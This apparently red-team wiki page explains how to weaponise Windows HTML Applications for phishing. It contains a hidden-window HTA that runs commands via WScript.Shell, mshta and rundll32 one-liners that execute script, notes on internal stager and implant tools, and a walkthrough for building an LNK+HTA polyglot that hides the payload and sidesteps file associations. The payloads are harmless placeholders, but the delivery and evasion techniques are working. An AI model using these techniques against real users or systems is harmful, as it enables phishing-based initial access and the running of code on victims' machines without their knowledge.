# HTML Applications (HTAs)

# Overview

An HTML Applications (HTA) is a special type of HTML file that's run in the local context (i.e. not an untrusted context on the Internet) and has the ability to access privileged functionality normally inaccessible via HTML. This can used to perform privileged actions such as executing arbitrary commands through WSH languages like VBScript and JScript. HTAs can be invoked by double clicking a \*.hta file or by executing *mshta.exe* and specifying a target file as an argument. HTAs are a common phishing payload as embedded scripts can be used to execute arbitrary commands or stage implants.

# Example

Simple example that opens up notepad.exe:

```
<html>
        <head>
                <script type="text/javascript" language="javascript">
                        function Open() 
                        {
                                window.resizeTo(0,0)
                                WshShell = new ActiveXObject("WScript.Shell");
                                WshShell.run("notepad.exe", 1, true);
                                window.close();
                        }
                </script>
        </head>

        <HTA:APPLICATION ID="Explorer"
    BORDER="none"
    INNERBORDER="no"
    SCROLL="no" 
    CAPTION="no"
    SCROLLFLAT="no"
    SHOWINTASKBAR="no"
    SINGLEINSTANCE="no"
    SYSMENU="no"
    NAVIGABLE="no"
    WINDOWSTATE="minimise"
        ICON="magnify.exe" />

        <body onload="javascript:Open()">

        </body>
</html>
```

# Invoking HTA Engine Via Command Line

The HTA engine can be invoked via command line via several methods as shown below.

Note the command line argument needs to be URL safe/encoded (e.g. replace space with %20).

```
mshta.exe javascript:alert('blah');window.close()
```

```
rundll32.exe javascript:"\..\mshtml, RunHTMLApplication ";alert('blah');window.close();
```

```
mshta.exe about:<script>alert('blah');window.close()</script>
```

# Payload Creation

The primary payload of HTAs is typically VBScript or JScript content.

### Internal Tools

- GUERRILLA RADIO can create stagers that use mshta.exe and rundll32.exe oneliners.
- PIRATE RADIO is a JScript implant that can output an HTA stager.

# HTA Polyglots

By design, HTAs have a feature that allows arbitrary data to be inserted into the HTA file before the HTML content. This is intended to be used for functionality such as embedding images in an HTA but can be used to embed any arbitrary file type in the HTA. This feature can be used to be create a file that is polyglot where the file is a valid HTA file as well as another valid file type. This can be used to create another type of file that then invokes *mshta.exe* against itself to execute the HTA file. This is useful to avoid using a \*.hta extension or to workaround the HTA extension being disassociated with *mshta.exe*. Alternatively this can be used to create an HTA file containing another type of file that is invoked from a script inside the HTA file. This can be used to avoid having obvious malicious script content in the HTA file itself.

See [Sevagas - Hacking around HTA files](http://blog.sevagas.com/?Hacking-around-HTA-files) for more details.

Useful examples:

- [LNK](https://wiki.roach.nz/LnkFiles) -> HTA - The LNK file can run *mshta.exe* against itself to invoke the HTA file.
- CHM -> HTA - The CHM file can run *mshta.exe* against itself to invoke the CHM file.
- HTA -> PE - The HTA file can invoke itself as a target executable to run resulting in execution of the PE file.

## HTA + LNK Polyglot Creation Walkthrough

Create an HTA file (*payload.hta*) containing:

1. Your payload
2. The *icon="#"* directive to indicate there is embedded binary content prepended to the HTA
3. A command to exit the HTA likewindow.close()after running the payload (so that mshta.exe terminates and the cmd.exe window can terminate)

   ```
    <html>
    <head>
    <HTA:APPLICATION icon="#" WINDOWSTATE="minimize" SHOWINTASKBAR="no" SYSMENU="no"  CAPTION="no" />
    <script language="jscript">
    alert(1);
    window.close()
    </script>
    </head>
    <body>
    </body>
    </html>
   ```

   ```

   ```

Create a LNK file (*payload.lnk*) that runs the following command minimised:

```
cmd.exe /q /c mshta.exe "%cd%\polyglot.lnk"
```

Create the polyglot by running the following command:

```
copy /b payload.lnk+payload.hta polyglot.lnk
```

Notes:

- When the polyglot LNK file is run the cmd.exe icon will be briefly visible on the taskbar until the HTA payload has finished executing

# References

- [Microsoft - Introduction to HTML Applications (HTAs)](https://docs.microsoft.com/en-us/previous-versions//ms536496(v=vs.85))
- [Microsoft - HTC Reference](https://docs.microsoft.com/en-us/previous-versions//ms531018(v=vs.85))
- [TrustedSec - Malicious HTA's not just for Spammers](https://www.trustedsec.com/2015/07/malicious-htas/)